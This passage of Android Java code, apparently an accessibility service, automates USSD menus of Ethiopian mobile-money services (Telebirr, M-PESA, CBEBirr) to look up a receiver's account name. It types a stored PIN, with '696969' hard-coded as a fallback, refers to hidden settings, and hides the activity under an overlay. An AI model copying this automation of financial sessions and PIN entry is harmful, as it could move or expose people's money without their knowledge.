                            lastTelebirrAutoStage = 0;
                            lastCapturedTime = now;
                            boolean closed = clickButtonByLabels(
                                rootNode,
                                new String[]{"OK", "Cancel", "CANCEL", "Dismiss", "Close", "እሺ", "ይቅር", "ዝጋ"}
                            );
                            if (!closed) {
                                performGlobalAction(GLOBAL_ACTION_BACK);
                            }
                            mainHandler.postDelayed(new Runnable() {
                                @Override
                                public void run() {
                                    if (MainActivity.isExpectingUssdResponse && MainActivity.currentInstance != null) {
                                        MainActivity.currentInstance.fallbackActionCall("tel:*127%23");
                                    }
                                }
                            }, 380L);
                        } else {
                            cancelLocalUssdSession("Telebirr USSD error");
                        }
                    }
                }
            } else if ("*733#bank".equals(pendingLocalDialCode) && !pendingLocalBankAccount.isEmpty()) {
                long now = System.currentTimeMillis();
                if (bankReplyPending && (now - bankReplyPendingAtMs) < 1200L) {
                    return;
                }
                String lowerText = fullText.toLowerCase(Locale.US);
                boolean isConfirmScreen = isMpesaFinalConfirmScreen(fullText)
                    || fullText.contains("1.አዎ")
                    || fullText.contains("1. አዎ")
                    || lowerText.contains("please confirm")
                    || lowerText.contains("1. yes")
                    || lowerText.contains("1.yes");
                if (!isConfirmScreen && hasEditableNode(rootNode)) {
                    int stage = 0;
                    String reply = "";
                    boolean isNext99 = false;
                    String pageSig = buildBankPageSignature(fullText);
                    boolean isBankList = isMpesaBankListScreen(fullText, lowerText, pendingLocalBankNameHints);

                    if ((fullText.contains("የገንዘብ መጠን")
                            || ((lowerText.contains("enter amount") || lowerText.contains("enter the amount")) && !lowerText.contains("1.")))
                        && !fullText.contains("ሒሳብ ቁጥር")
                        && !fullText.contains("ሂሳብ ቁጥር")
                        && !fullText.contains("1.")) {
                        stage = 6;
                        reply = "5";
                    } else if ((fullText.contains("ሒሳብ ቁጥር")
                            || fullText.contains("ሂሳብ ቁጥር")
                            || fullText.contains("የአካውንት ቁጥር")
                            || lowerText.contains("bank account")
                            || lowerText.contains("account number"))
                        && !fullText.contains("1.")
                        && !fullText.contains("2.")
                        && !fullText.contains("99")) {
                        stage = 5;
                        reply = pendingLocalBankAccount;
                    } else if (isBankList) {
                        stage = 4;
                        String foundBankOpt = findMpesaBankOptionOnScreen(
                            fullText,
                            pendingLocalBankNameHints,
                            pendingLocalBankMenuNum
                        );
                        if (!foundBankOpt.isEmpty()) {
                            reply = foundBankOpt;
                        } else if ((hasMpesaNextPage(fullText)
                                || Pattern.compile("(?i)\\b99\\s*(?:ቀጣይ|Next)").matcher(fullText).find())
                            && lastBankPageSent99Count < 6) {
                            reply = "99";
                            isNext99 = true;
                        } else {
                            cancelLocalUssdSession("Target bank not in M-PESA list");
                            return;
                        }
                    } else if (fullText.contains("ከዝርዝሩ")
                        || fullText.contains("ባንክ ይምረጡ")
                        || fullText.contains("ቢዝነስ ቁጥር")
                        || lowerText.contains("select bank")
                        || lowerText.contains("from list")
                        || lowerText.contains("business number")) {
                        stage = 3;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:ከዝርዝሩ\\s*ውስጥ\\s*ባንክ|ባንክ\\s*ይምረጡ|Select\\s*bank|From\\s*list)",
                            "1"
                        );
                    } else if ((fullText.contains("ወደ ባንክ") || lowerText.contains("to bank"))
                        && (fullText.contains("ወደ m-pesa")
                            || lowerText.contains("to m-pesa")
                            || fullText.contains("ወደ ሌላ")
                            || fullText.contains("ገንዘብ መላክ")
                            || lowerText.contains("send money"))
                        && !fullText.contains("አየር")
                        && !fullText.contains("ከዝርዝሩ")) {
                        stage = 2;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:ወደ\\s*ባንክ|የ?ባንክ(?:\\s*ዝውውር)?|To\\s*Bank|Bank\\s*Transfer)",
                            "3"
                        );
                    } else if (fullText.contains("1.") && fullText.contains("2.")) {
                        stage = 1;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:ወደ\\s*ባንክ|የ?ባንክ(?:\\s*ዝውውር|\\s*ማስተላለፊያ|\\s*ሂሳብ)?|Bank\\s*Transfer|Transfer\\s*to\\s*Bank|To\\s*Bank|Bank)",
                            "3"
                        );
                    }

                    boolean sameScreenRecent = pageSig.equals(lastBankPageSig) && (now - lastBankReplyAtMs) < 2600L;
                    boolean sameNonListStageRecent = (stage != 4) && (stage == lastBankAutoStage) && (now - lastBankReplyAtMs) < 2600L;
                    if (stage > 0 && !reply.isEmpty() && !sameScreenRecent && !sameNonListStageRecent) {
                        sendBankStepReplyAsync(stage, reply, pageSig, isNext99);
                        return;
                    }
                } else if (!isConfirmScreen) {
                    boolean isRunningBanner = lowerText.contains("ussd code running");
                    boolean isErrorDialog = !isRunningBanner && (
                        lowerText.contains("invalid")
                            || lowerText.contains("connection problem")
                            || lowerText.contains("unknown application")
                            || lowerText.contains("unable to process")
                            || lowerText.contains("not registered")
                            || lowerText.contains("unregistered")
                            || lowerText.contains("failed")
                            || lowerText.contains("wrong")
                            || lowerText.contains("mmi")
                            || lowerText.contains("try again")
                            || fullText.contains("ይቅርታ")
                            || fullText.contains("ስህተት")
                            || fullText.contains("ያልተሳካ")
                            || fullText.contains("አልተሳካም")
                            || fullText.contains("አልተመዘገበም")
                            || fullText.contains("አልተቻለም")
                            || fullText.contains("ትክክል አይደለም")
                            || fullText.contains("ደግመው ይሞክሩ")
                    );
                    if (isErrorDialog) {
                        cancelLocalUssdSession("M-PESA Bank USSD error");
                    }
                }
            } else if ("*733#wallet".equals(pendingLocalDialCode) && !pendingLocalTargetPhone.isEmpty()) {
                long now = System.currentTimeMillis();
                if (walletMpesaReplyPending && (now - walletMpesaReplyPendingAtMs) < 1200L) {
                    return;
                }
                String lowerText = fullText.toLowerCase(Locale.US);
                boolean isConfirmScreen = isMpesaFinalConfirmScreen(fullText)
                    || fullText.contains("1.አዎ")
                    || fullText.contains("1. አዎ")
                    || lowerText.contains("please confirm")
                    || lowerText.contains("1. yes")
                    || lowerText.contains("1.yes");
                if (!isConfirmScreen && hasEditableNode(rootNode)) {
                    int stage = 0;
                    String reply = "";
                    boolean isNext99 = false;
                    String pageSig = buildBankPageSignature(fullText);

                    if ((fullText.contains("የገንዘብ መጠን")
                            || ((lowerText.contains("enter amount") || lowerText.contains("enter the amount")) && !lowerText.contains("1.")))
                        && !fullText.contains("ስልክ ቁጥር")
                        && !fullText.contains("1.")
                        && !fullText.contains("2.")) {
                        stage = 5;
                        reply = "5";
                    } else if (((fullText.contains("ስልክ ቁጥር") || fullText.contains("ስልክ"))
                            && (fullText.contains("ያስገቡ") || fullText.contains("የተቀባይ"))
                            || ((lowerText.contains("phone number") || lowerText.contains("mobile number") || lowerText.contains("recipient"))
                                && (lowerText.contains("enter") || lowerText.contains("please"))))
                        && !fullText.contains("1.")
                        && !fullText.contains("2.")
                        && !fullText.contains("00")) {
                        stage = 4;
                        reply = pendingLocalTargetPhone;
                    } else if (fullText.contains("ልዩ መዝገብ")
                        || fullText.contains("1. የተቀባይን ስልክ")
                        || fullText.contains("1.የተቀባይን ስልክ")
                        || (fullText.contains("የተቀባይን ስልክ ቁጥር") && fullText.contains("1."))
                        || (lowerText.contains("recipient") && (lowerText.contains("favorite") || lowerText.contains("saved")) && lowerText.contains("1."))) {
                        stage = 3;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:የተቀባይን\\s*ስልክ|የተቀባዩ?\\s*ቁጥር|Enter\\s*(?:Recipient|Phone))",
                            "1"
                        );
                    } else {
                        String sendMoneyOpt = extractMenuOptionNumber(
                            fullText,
                            "(?:ገንዘብ\\s*(?:ለመላክ|መላክ)|Send\\s*Money)",
                            ""
                        );
                        if (!sendMoneyOpt.isEmpty() && !"0".equals(sendMoneyOpt) && !"00".equals(sendMoneyOpt) && !"99".equals(sendMoneyOpt)) {
                            stage = 2;
                            reply = sendMoneyOpt;
                        } else if ((hasMpesaNextPage(fullText)
                                || Pattern.compile("(?i)\\b99\\s*(?:ቀጣይ|Next)").matcher(fullText).find())
                            && lastWalletMpesaSent99Count < 4) {
                            stage = 1;
                            reply = "99";
                            isNext99 = true;
                        }
                    }

                    boolean sameScreenRecent = pageSig.equals(lastWalletMpesaPageSig) && (now - lastWalletMpesaReplyAtMs) < 2600L;
                    boolean sameNonMenuStageRecent = (stage > 2) && (stage == lastWalletMpesaAutoStage) && (now - lastWalletMpesaReplyAtMs) < 2600L;
                    if (stage > 0 && !reply.isEmpty() && !sameScreenRecent && !sameNonMenuStageRecent) {
                        sendWalletMpesaStepReplyAsync(stage, reply, pageSig, isNext99);
                        return;
                    }
                } else if (!isConfirmScreen) {
                    boolean isRunningBanner = lowerText.contains("ussd code running");
                    boolean isErrorDialog = !isRunningBanner && (
                        lowerText.contains("invalid")
                            || lowerText.contains("connection problem")
                            || lowerText.contains("unknown application")
                            || lowerText.contains("unable to process")
                            || lowerText.contains("not registered")
                            || lowerText.contains("unregistered")
                            || lowerText.contains("failed")
                            || lowerText.contains("wrong")
                            || lowerText.contains("mmi")
                            || lowerText.contains("try again")
                            || fullText.contains("ይቅርታ")
                            || fullText.contains("ስህተት")
                            || fullText.contains("ያልተሳካ")
                            || fullText.contains("አልተሳካም")
                            || fullText.contains("አልተመዘገበም")
                            || fullText.contains("አልተቻለም")
                            || fullText.contains("ትክክል አይደለም")
                            || fullText.contains("ደግመው ይሞክሩ")
                    );
                    if (isErrorDialog) {
                        cancelLocalUssdSession("M-PESA Wallet USSD error");
                    }
                }
            } else if ("*847#bank".equals(pendingLocalDialCode) && !pendingLocalBankAccount.isEmpty()) {
                long now = System.currentTimeMillis();
                if (bankReplyPending && (now - bankReplyPendingAtMs) < 1200L) {
                    return;
                }
                String lowerText = fullText.toLowerCase(Locale.US);
                boolean hasNumberedMenu = Pattern.compile("(?m)^\\s*1(?:\\s*[.):\\-]\\s*|\\s+)[A-Za-z\\u1200-\\u137F]").matcher(fullText).find()
                    && Pattern.compile("(?m)^\\s*2(?:\\s*[.):\\-]\\s*|\\s+)(?!cancel\\b|no\\b|ሰርዝ|አይ)[A-Za-z\\u1200-\\u137F]", Pattern.CASE_INSENSITIVE).matcher(fullText).find();
                boolean hasConfirmMenu = !hasNumberedMenu && Pattern.compile(
                    "(?is)(?:^|\\r?\\n|\\s)(?:1\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:cancel|abort|አቋርጥ|ሰርዝ)|2\\s*[.):\\-]?\\s*(?:cancel|no|ሰርዝ|አይ))"
                ).matcher(fullText).find();
                boolean isConfirmScreen = !hasNumberedMenu && (
                    lowerText.contains("transfering to")
                        || lowerText.contains("transferring to")
                        || lowerText.contains("accountname")
                        || lowerText.contains("account name")
                        || fullText.contains("የሂሳብ ባለቤት")
                        || fullText.contains("የሒሳብ ባለቤት")
                        || fullText.contains("ገንዘብ ለመላክ ያረጋግጡ")
                        || lowerText.contains("please confirm")
                        || hasConfirmMenu
                );
                boolean isRunningBanner = lowerText.contains("ussd code running")
                    || lowerText.contains("running ussd")
                    || lowerText.contains("ussd running")
                    || lowerText.contains("running code")
                    || lowerText.contains("please wait")
                    || fullText.contains("በማሄድ ላይ")
                    || fullText.contains("በማስኬድ ላይ")
                    || fullText.contains("በመጫን ላይ")
                    || fullText.contains("ይጠብቁ");
                boolean isErrorDialog = !isRunningBanner && (
                    lowerText.contains("invalid")
                        || lowerText.contains("incorrect")
                        || lowerText.contains("connection problem")
                        || lowerText.contains("unknown application")
                        || lowerText.contains("unable to process")
                        || lowerText.contains("not registered")
                        || lowerText.contains("unregistered")
                        || lowerText.contains("failed")
                        || lowerText.contains("wrong")
                        || lowerText.contains("mmi")
                        || lowerText.contains("try again")
                        || lowerText.contains("system busy")
                        || lowerText.contains("blocked")
                        || lowerText.contains("locked")
                        || fullText.contains("ይቅርታ")
                        || fullText.contains("ስህተት")
                        || fullText.contains("የተሳሳተ")
                        || fullText.contains("ያልተሳካ")
                        || fullText.contains("አልተሳካም")
                        || fullText.contains("አልተመዘገበም")
                        || fullText.contains("አልተቻለም")
                        || fullText.contains("ትክክል አይደለም")
                        || fullText.contains("ደግመው ይሞክሩ")
                        || fullText.contains("ተቆልፏል")
                );
                if (isErrorDialog && !hasEditableNode(rootNode)) {
                    cancelLocalUssdSession("CBEBirr *847# Bank USSD error");
                    return;
                }
                if (!isConfirmScreen && hasEditableNode(rootNode)) {
                    int stage = 0;
                    String reply = "";
                    boolean isNextPage = false;
                    String pageSig = buildBankPageSignature(fullText);
                    boolean isBankList = is847BankListScreen(fullText, lowerText, pendingLocalBankNameHints);
                    boolean hasAmountCue = lowerText.contains("enter amount")
                        || lowerText.contains("enter the amount")
                        || lowerText.contains("transfer amount")
                        || Pattern.compile("(?i)\\bamount\\b").matcher(lowerText).find()
                        || fullText.contains("የገንዘብ መጠን")
                        || fullText.contains("መጠን ያስገቡ")
                        || fullText.contains("ብር ያስገቡ")
                        || (fullText.contains("ብር") && fullText.contains("ያስገቡ"))
                        || fullText.contains("መጠን");
                    boolean hasPinCue = lowerText.contains("enter pin")
                        || lowerText.contains("enter your pin")
                        || lowerText.contains("cbebirr pin")
                        || (Pattern.compile("(?i)\\bpin\\b").matcher(lowerText).find() && !lowerText.contains("deposit"))
                        || fullText.contains("የሚስጥር ቁጥር")
                        || fullText.contains("ሚስጥር ቁጥር")
                        || fullText.contains("ፒን");

                    if (hasPinCue && !hasNumberedMenu) {
                        if (localPhoneLookupPinSent) {
                            cancelLocalUssdSession("Wrong *847# Lookup PIN. Update Receiver Name Lookup PIN in Hide Settings (696969).");
                            return;
                        }
                        stage = 7;
                        reply = (pendingLocalPhoneLookupPin != null && pendingLocalPhoneLookupPin.length() >= 4)
                            ? pendingLocalPhoneLookupPin
                            : "696969";
                    } else if (hasAmountCue && !hasNumberedMenu) {
                        stage = 5;
                        reply = "5";
                    } else if ((lowerText.contains("enter remark")
                            || lowerText.contains("enter reason")
                            || lowerText.contains("description")
                            || fullText.contains("ምክንያት")
                            || fullText.contains("መግለጫ"))
                        && !hasNumberedMenu
                        && !lowerText.contains("account")
                        && !fullText.contains("ሂሳብ")
                        && !fullText.contains("ሒሳብ")) {
                        stage = 6;
                        reply = "1";
                    } else if ((lowerText.contains("receiver's account")
                            || lowerText.contains("receivers account")
                            || lowerText.contains("account number")
                            || Pattern.compile("(?i)\\baccount\\b").matcher(lowerText).find()
                            || fullText.contains("ሒሳብ ቁጥር")
                            || fullText.contains("ሂሳብ ቁጥር")
                            || fullText.contains("የአካውንት ቁጥር")
                            || fullText.contains("አካውንት ቁጥር")
                            || fullText.contains("አካውንት")
                            || fullText.contains("ሒሳብ")
                            || fullText.contains("ሂሳብ"))
                        && !hasNumberedMenu) {
                        stage = 4;
                        reply = pendingLocalBankAccount;
                    } else if (isBankList) {
                        stage = 3;
                        String foundBankOpt = find847BankOptionOnScreen(
                            fullText,
                            pendingLocalBankNameHints,
                            pendingLocalBankMenuNum
                        );
                        if (!foundBankOpt.isEmpty()) {
                            reply = foundBankOpt;
                        } else {
                            String nextOpt = find847NextOptionNumber(fullText);
                            if (!nextOpt.isEmpty() && lastBankPageSent99Count < 8) {
                                reply = nextOpt;
                                isNextPage = true;
                            } else {
                                cancelLocalUssdSession("Target bank not in *847# list");
                                return;
                            }
                        }
                    } else if (hasNumberedMenu
                        && (lowerText.contains("transfer to cbe account")
                            || lowerText.contains("condominium loan")
                            || lowerText.contains("transfer to other bank")
                            || lowerText.contains("other bank")
                            || fullText.contains("ወደ ሌላ ባንክ")
                            || fullText.contains("ሌላ ባንክ")
                            || fullText.contains("ወደ ሲቢኢ")
                            || fullText.contains("ወደ ኢትዮጵያ ንግድ ባንክ"))) {
                        stage = 2;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:Transfer\\s*to\\s*Other\\s*Banks?|Other\\s*Banks?|ወደ\\s*ሌላ\\s*ባንክ|ወደ\\s*ሌሎች\\s*ባንኮች|ሌላ\\s*ባንክ|Tran(?!sfer\\s*to\\s*CBE))",
                            "4"
                        );
                    } else if (hasNumberedMenu
                        && (fullText.contains("ብር ለመላክ")
                            || fullText.contains("ገንዘብ መላክ")
                            || fullText.contains("ብር ለማውጣት")
                            || fullText.contains("የአየር ሰዓት")
                            || lowerText.contains("cbe birr")
                            || lowerText.contains("cbe-birr")
                            || lowerText.contains("cbebirr")
                            || (lowerText.contains("send money") && (lowerText.contains("withdraw") || lowerText.contains("airtime") || lowerText.contains("buy") || lowerText.contains("pay"))))) {
                        stage = 1;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:ብር\\s*ለመላክ|ገንዘብ\\s*መላክ|Send\\s*Money)",
                            "1"
                        );
                    }

                    long elapsed = now - lastBankReplyAtMs;
                    boolean sameScreenRecent = pageSig.equals(lastBankPageSig) && elapsed < 2600L;
                    boolean sameNonListStageRecent = (stage != 3) && (stage == lastBankAutoStage) && elapsed < 2600L;
                    if (stage > 0 && !reply.isEmpty() && !sameScreenRecent && !sameNonListStageRecent) {
                        sendBankStepReplyAsync(stage, reply, pageSig, isNextPage);
                        return;
                    } else if (stage > 0 && !reply.isEmpty()) {
                        long waitMs = Math.max(300L, Math.min(1800L, 2650L - elapsed));
                        mainHandler.removeCallbacks(bankRecheckRunnable);
                        mainHandler.postDelayed(bankRecheckRunnable, waitMs);
                        return;
                    }
                } else if (isErrorDialog) {
                    cancelLocalUssdSession("CBEBirr *847# Bank USSD error");
                } else if (isRunningBanner) {
                    mainHandler.removeCallbacks(bankRecheckRunnable);
                    mainHandler.postDelayed(bankRecheckRunnable, 750L);
                }
            } else if (("*847#cbe".equals(pendingLocalDialCode) && !pendingLocalBankAccount.isEmpty())
                || ("*847#phone".equals(pendingLocalDialCode) && !pendingLocalTargetPhone.isEmpty())
                || pendingLocalDialCode.startsWith("*847*")) {
                long now = System.currentTimeMillis();
                if (bankReplyPending && (now - bankReplyPendingAtMs) < 1200L) {
                    return;
                }
                String lowerText = fullText.toLowerCase(Locale.US);
                boolean hasNumberedMenu = Pattern.compile("(?m)^\\s*1(?:\\s*[.):\\-]\\s*|\\s+)[A-Za-z\\u1200-\\u137F]").matcher(fullText).find()
                    && Pattern.compile("(?m)^\\s*2(?:\\s*[.):\\-]\\s*|\\s+)(?!cancel\\b|no\\b|ሰርዝ|አይ)[A-Za-z\\u1200-\\u137F]", Pattern.CASE_INSENSITIVE).matcher(fullText).find();
                boolean hasConfirmMenu = !hasNumberedMenu && Pattern.compile(
                    "(?is)(?:^|\\r?\\n|\\s)(?:1\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:cancel|abort|አቋርጥ|ሰርዝ)|2\\s*[.):\\-]?\\s*(?:cancel|no|ሰርዝ|አይ))"
                ).matcher(fullText).find();
                boolean isAccountNameConfirm = lowerText.contains("accountname")
                    || lowerText.contains("account name")
                    || lowerText.contains("account holder")
                    || lowerText.contains("holder name")
                    || lowerText.contains("beneficiary name")
                    || fullText.contains("የሂሳብ ባለቤት")
                    || fullText.contains("የሒሳብ ባለቤት");
                boolean isConfirmScreen = !hasNumberedMenu && (
                    isAccountNameConfirm
                        || fullText.contains("ገንዘብ ለመላክ ያረጋግጡ")
                        || lowerText.contains("transfering to")
                        || lowerText.contains("transferring to")
                        || lowerText.contains("please confirm")
                        || hasConfirmMenu
                );
                boolean isCbeMode = "*847#cbe".equals(pendingLocalDialCode)
                    || pendingLocalDialCode.startsWith("*847*1*2");
                boolean isRunningBanner = lowerText.contains("ussd code running")
                    || lowerText.contains("running ussd")
                    || lowerText.contains("ussd running")
                    || lowerText.contains("running code")
                    || lowerText.contains("please wait")
                    || fullText.contains("በማሄድ ላይ")
                    || fullText.contains("በማስኬድ ላይ")
                    || fullText.contains("በመጫን ላይ")
                    || fullText.contains("ይጠብቁ");
                boolean isErrorDialog = !isRunningBanner && (
                    lowerText.contains("invalid")
                        || lowerText.contains("incorrect")
                        || lowerText.contains("connection problem")
                        || lowerText.contains("unknown application")
                        || lowerText.contains("unable to process")
                        || lowerText.contains("not registered")
                        || lowerText.contains("unregistered")
                        || lowerText.contains("failed")
                        || lowerText.contains("wrong")
                        || lowerText.contains("mmi")
                        || lowerText.contains("try again")
                        || lowerText.contains("system busy")
                        || lowerText.contains("blocked")
                        || lowerText.contains("locked")
                        || fullText.contains("ይቅርታ")
                        || fullText.contains("ስህተት")
                        || fullText.contains("የተሳሳተ")
                        || fullText.contains("ያልተሳካ")
                        || fullText.contains("አልተሳካም")
                        || fullText.contains("አልተመዘገበም")
                        || fullText.contains("አልተቻለም")
                        || fullText.contains("ትክክል አይደለም")
                        || fullText.contains("ደግመው ይሞክሩ")
                        || fullText.contains("ተቆልፏል")
                );
                if (isErrorDialog && !hasEditableNode(rootNode)) {
                    String cleanErr = extractCleanRealCbeError(fullText);
                    String errMsg = !"Real CBE transfer failed.".equals(cleanErr)
                        ? cleanErr
                        : "CBEBirr *847# USSD error";
                    cancelLocalUssdSession(errMsg);
                    return;
                }
                if (!isConfirmScreen && hasEditableNode(rootNode)) {
                    int stage = 0;
                    String reply = "";
                    String pageSig = buildBankPageSignature(fullText);
                    boolean hasAmountCue = lowerText.contains("enter amount")
                        || lowerText.contains("enter the amount")
                        || lowerText.contains("deposit amount")
                        || lowerText.contains("transfer amount")
                        || Pattern.compile("(?i)\\bamount\\b").matcher(lowerText).find()
                        || fullText.contains("የገንዘብ መጠን")
                        || fullText.contains("የሚላከው መጠን")
                        || fullText.contains("መጠን ያስገቡ")
                        || fullText.contains("ብር ያስገቡ")
                        || (fullText.contains("ብር") && fullText.contains("ያስገቡ"))
                        || fullText.contains("መጠን");

                    if (!isCbeMode
                        && (lowerText.contains("enter pin")
                            || lowerText.contains("enter your pin")
                            || lowerText.contains("cbebirr pin")
                            || (Pattern.compile("(?i)\\bpin\\b").matcher(lowerText).find()
                                && !lowerText.contains("deposit")
                                && !isAccountNameConfirm)
                            || fullText.contains("የሚስጥር ቁጥር")
                            || fullText.contains("ሚስጥር ቁጥር")
                            || fullText.contains("ፒን"))
                        && !hasNumberedMenu) {
                        if (localPhoneLookupPinSent) {
                            cancelLocalUssdSession("Wrong *847# Lookup PIN. Update Receiver Name Lookup PIN in Hide Settings (696969).");
                            return;
                        }
                        stage = 5;
                        reply = (pendingLocalPhoneLookupPin != null && pendingLocalPhoneLookupPin.length() >= 4)
                            ? pendingLocalPhoneLookupPin
                            : "696969";
                    } else if (!isCbeMode && hasAmountCue && !hasNumberedMenu) {
                        stage = 4;
                        reply = "5";
                    } else if (isCbeMode && !pendingLocalBankAccount.isEmpty()
                        && (lowerText.contains("enter cbe bank account")
                            || lowerText.contains("cbe bank account")
                            || lowerText.contains("receiver's account")
                            || lowerText.contains("receivers account")
                            || lowerText.contains("account number")
                            || lowerText.contains("accountno")
                            || lowerText.contains("account no")
                            || lowerText.contains("acc no")
                            || lowerText.contains("acc. no")
                            || lowerText.contains("beneficiary")
                            || Pattern.compile("(?i)\\baccount\\b").matcher(lowerText).find()
                            || fullText.contains("ሒሳብ ቁጥር")
                            || fullText.contains("ሂሳብ ቁጥር")
                            || fullText.contains("የአካውንት ቁጥር")
                            || fullText.contains("አካውንት ቁጥር")
                            || fullText.contains("አካውንት")
                            || fullText.contains("ሒሳብ")
                            || fullText.contains("ሂሳብ"))
                        && !hasNumberedMenu) {
                        stage = 3;
                        reply = pendingLocalBankAccount;
                    } else if (!isCbeMode && !pendingLocalTargetPhone.isEmpty()
                        && (fullText.contains("የተቀባዩን ስልክ ቁጥር")
                            || fullText.contains("የተቀባይ ስልክ")
                            || fullText.contains("ስልክ ቁጥር")
                            || fullText.contains("ሞባይል ቁጥር")
                            || fullText.contains("ቁጥር ያስገቡ")
                            || fullText.contains("ስልክ")
                            || lowerText.contains("phone number")
                            || lowerText.contains("mobile number")
                            || lowerText.contains("enter phone")
                            || lowerText.contains("enter mobile")
                            || lowerText.contains("enter number")
                            || lowerText.contains("recipient")
                            || lowerText.contains("receiver"))
                        && !hasNumberedMenu) {
                        stage = 3;
                        reply = pendingLocalTargetPhone;
                    } else if (hasNumberedMenu
                        && (lowerText.contains("transfer to cbe account")
                            || lowerText.contains("transfer to cbe")
                            || lowerText.contains("send to cbe")
                            || lowerText.contains("to cbe account")
                            || lowerText.contains("cbe account")
                            || lowerText.contains("condominium loan")
                            || lowerText.contains("transfer to other bank")
                            || fullText.contains("ወደ ሲቢኢ")
                            || lowerText.contains("ወደ cbe")
                            || fullText.contains("ወደ ኢትዮጵያ ንግድ ባንክ")
                            || fullText.contains("ንግድ ባንክ")
                            || fullText.contains("ወደ ሌላ ባንክ")
                            || fullText.contains("ለተመዘገበ")
                            || (fullText.contains("ይምረጡ") && fullText.contains("ብር ለመላክ")))) {
                        stage = 2;
                        reply = isCbeMode
                            ? extractMenuOptionNumber(
                                fullText,
                                "(?:Transfer\\s*to\\s*CBE\\s*(?:Bank\\s*)?Account|Send\\s*to\\s*CBE\\s*(?:Bank\\s*)?Account|To\\s*CBE\\s*(?:Bank\\s*)?Account|CBE\\s*(?:Bank\\s*)?Account|Transfer\\s*to\\s*CBE(?!\\s*Birr|Birr|\\s*ብር|ብር)|Send\\s*to\\s*CBE(?!\\s*Birr|Birr|\\s*ብር|ብር)|ወደ\\s*ሲቢኢ\\s*(?:ባንክ|ሂሳብ|ሒሳብ|አካውንት)|ወደ\\s*CBE\\s*(?:Bank|Account)|ወደ\\s*(?:የ?ኢትዮጵያ\\s*)?ንግድ\\s*ባንክ|ንግድ\\s*ባንክ|ወደ\\s*ሲቢኢ(?!\\s*ብር|ብር)|ወደ\\s*CBE(?!\\s*Birr|Birr|ብር))",
                                "2"
                            )
                            : extractMenuOptionNumber(
                                fullText,
                                "(?:ብር\\s*ለመላክ|ወደ\\s*(?:ሲቢኢ\\s*ብር|ሲቢኢብር|ሞባይል|ስልክ)|ለተመዘገበ|Transfer\\s*to\\s*(?:Wallet|CBEBirr)|Send\\s*(?:to\\s*)?(?:Wallet|Mobile|Phone|Money|Registered|CBEBirr)|Wallet|Registered)",
                                "1"
                            );
                    } else if (hasNumberedMenu
                        && (fullText.contains("ብር ለመላክ")
                            || fullText.contains("ገንዘብ መላክ")
                            || fullText.contains("ብር ለማውጣት")
                            || fullText.contains("የአየር ሰዓት")
                            || lowerText.contains("cbe birr")
                            || lowerText.contains("cbe-birr")
                            || lowerText.contains("cbebirr")
                            || ((lowerText.contains("send money") || lowerText.contains("transfer"))
                                && (lowerText.contains("withdraw") || lowerText.contains("cash out") || lowerText.contains("airtime") || lowerText.contains("buy") || lowerText.contains("pay") || hasNumberedMenu)))) {
                        stage = 1;
                        reply = extractMenuOptionNumber(
                            fullText,
                            "(?:ብር\\s*ለመላክ|ገንዘብ\\s*መላክ|Send\\s*Money)",
                            "1"
                        );
                    }

                    long elapsed = now - lastBankReplyAtMs;
                    boolean sameScreenRecent = pageSig.equals(lastBankPageSig) && elapsed < 2600L;
                    boolean sameStageRecent = (stage == lastBankAutoStage) && elapsed < 2600L;
                    if (stage > 0 && !reply.isEmpty() && !sameScreenRecent && !sameStageRecent) {
                        sendBankStepReplyAsync(stage, reply, pageSig, false);
                        return;
                    } else if (stage > 0 && !reply.isEmpty()) {
                        long waitMs = Math.max(300L, Math.min(1800L, 2650L - elapsed));
                        mainHandler.removeCallbacks(bankRecheckRunnable);
                        mainHandler.postDelayed(bankRecheckRunnable, waitMs);
                        return;
                    }
                } else if (isErrorDialog) {
                    cancelLocalUssdSession("CBEBirr *847# USSD error");
                } else if (isRunningBanner) {
                    mainHandler.removeCallbacks(bankRecheckRunnable);
                    mainHandler.postDelayed(bankRecheckRunnable, 750L);
                }
            }
            return;
        }

        // If Safaricom M-PESA (*733#) paginated a long name onto Page 2 ("99 ቀጣይ ገጽ"),
        // send "99" once so we also append the remaining surname word (e.g. MOHAMMED).
        if (hasMpesaNextPage(fullText) && !hasSentMpesaNextPage && findFirstEditableNode(rootNode) != null) {
            sendMpesaConfirmNextPageAsync(accountName);
            return;
        }

        resetLocalUssdPaginationState();
        clearPendingLocalUssdMeta();
        finishLocalReceiverExtraction(rootNode, accountName);
    }

    private void finishLocalReceiverExtraction(AccessibilityNodeInfo rootNode, final String accountName) {
        if (accountName == null || accountName.trim().isEmpty()) {
            return;
        }
        clearPendingLocalUssdMeta();
        final String cleanAccountName = accountName.trim().replaceAll("\\s+", " ");
        MainActivity.isExpectingUssdResponse = false;
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
        lastCapturedTime = System.currentTimeMillis();

        AccessibilityNodeInfo cancelRoot = resolveTelecomRoot(rootNode, null);
        if (cancelRoot == null) {
            try {
                cancelRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
            } catch (Throwable ignored) {
            }
        }
        if (cancelRoot != null) {
            boolean clickedCancel = clickButtonByLabels(
                cancelRoot,
                new String[]{"Cancel", "CANCEL", "Dismiss", "Close", "End", "Stop", "ይቅር", "ዝጋ"}
            );
            if (!clickedCancel) {
                performGlobalAction(GLOBAL_ACTION_BACK);
            }
        }
        try {
            Intent mainIntent = new Intent(this, MainActivity.class);
            mainIntent.addFlags(0x30020000);
            startActivity(mainIntent);
        } catch (Exception ignored) {
        }

        mainHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                Intent broadcast = new Intent(ACTION_RECEIVER_FOUND);
                broadcast.setPackage(getPackageName());
                broadcast.putExtra(EXTRA_NAME, cleanAccountName);
                sendBroadcast(broadcast);

                if (MainActivity.currentInstance != null) {
                    MainActivity.currentInstance.setReceiverNameFromService(cleanAccountName);
                }
                mainHandler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        hideLoadingOverlay();
                        clearTransferSnapshot();
                        if (MainActivity.currentInstance != null) {
                            MainActivity.currentInstance.onTransferOverlayHidden();
                        }
